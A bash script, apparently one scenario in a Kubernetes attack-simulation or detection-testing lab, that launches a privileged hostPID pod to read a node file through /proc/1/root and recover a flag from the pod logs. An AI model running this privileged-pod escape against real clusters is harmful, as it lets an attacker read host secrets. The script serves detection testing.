#!/usr/bin/env bash
# S2 / variant B: privileged pod reads the node file in its OWN command; attacker
# collects it from the logs. No exec -> a different audit footprint from A.
SCENARIO="s2-privileged-pod"; VARIANT="b"; NS="ops"; SA="deployer"
source "$(dirname "${BASH_SOURCE[0]}")/../lib.sh"
RUN_ID="${SCENARIO}-${VARIANT}-$(rid)"
POD="pwn-${VARIANT}-$(rid | tr '[:upper:]' '[:lower:]')"
make_kubeconfig "$NS" "$SA"

START=$(ts); echo "[$RUN_ID] start"
cat <<EOF | k apply -f - >/dev/null 2>&1 || true
apiVersion: v1
kind: Pod
metadata:
  name: $POD
  namespace: $NS
spec:
  hostPID: true
  restartPolicy: Never
  containers:
  - name: c
    image: busybox:1.36
    command: ["sh", "-c", "cat /proc/1/root/node-secret-s2.txt"]
    securityContext:
      privileged: true
EOF
for _ in $(seq 30); do p=$(k get pod "$POD" -o jsonpath='{.status.phase}' 2>/dev/null || true); [[ "$p" == Succeeded || "$p" == Running ]] && break; sleep 2; done
FLAG=$(k logs "$POD" 2>/dev/null || true)
END=$(ts)

[[ "$FLAG" == FLAG-* ]] && G=yes || G=no
echo "[$RUN_ID] end goal=$G recovered='$FLAG'"
record_run "$G"
k delete pod "$POD" --wait=false --ignore-not-found >/dev/null 2>&1 || true   # teardown, outside the run window
